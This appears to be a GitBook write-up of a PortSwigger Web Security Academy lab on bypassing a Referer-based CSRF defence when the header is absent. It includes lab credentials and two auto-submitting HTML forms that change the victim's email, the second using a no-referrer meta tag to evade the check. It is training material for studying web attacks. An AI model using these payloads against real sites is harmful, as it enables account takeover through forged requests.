---
title: "CSRF with Referer Validation Only When Present | PortSwigger"
description: >-
  CSRF with Referer Validation Only When Present notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: repeat
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# CSRF with Referer Validation Only When Present

### CSRF Where Referer Validation Depends on Header Being Present

{% embed URL="https://portswigger.net/web-security/CSRF/bypassing-referer-based-defenses/lab-referer-validation-depends-on-header-being-present" %}

The email change functionality of this lab is vulnerable to a CSRF attack. The server tries to block cross-domain requests by checking the header **Referer**, but there is an unsafe fallback management that accepts the query if the Referer header is missing.

* Recommended Account: `wiener:peter` (use this account to reproduce the scenario from the victim).

The server checks the **Referer** field to find out where the request came from and rejects requests whose Referer is not the site's.

<figure><img src="../../.gitbook/assets/image (376).png" alt="" width="543"><figcaption></figcaption></figure>

* By sending a POST form from the operating server, the answer returns: **"Invalid referer header"** — the check works when the header is present and incorrect.

```html
<form class="login-form" name="change-email-form" action="https://0a2300750347b0c680ee030e005f0042.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="hacked@jord4n.pro">
</form>

<script>

document.forms[0].submit();
</script>
```

`"Invalid referer header"`

<figure><img src="../../.gitbook/assets/image (377).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (378).png" alt=""><figcaption></figcaption></figure>

However, if the request arrives **without** referer header, the server accepts the request (dangerous folding behavior).

<figure><img src="../../.gitbook/assets/image (379).png" alt=""><figcaption></figcaption></figure>

#### Operating Method (principle)

1. Host a page on the exploit server that submits a POST form to `/my-account/change-email` with the attacking email.
2. Force the exploit page to **remove** browser Referer header so that validation fails as a blocking (since the server accepts the absence of Referer).
3. A simple way to ask the browser not to send Referer is to add a `<meta name="referrer" content="no-referrer">` tag to the exploit page before submitting the form.

```html
<head>
   <meta name="referrer" content="no-referrer">
</head>
<form class="login-form" name="change-email-form" action="https://0a2300750347b0c680ee030e005f0042.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="hacked@jord4n.pro">
</form>

<script>

document.forms[0].submit();
</script>
```
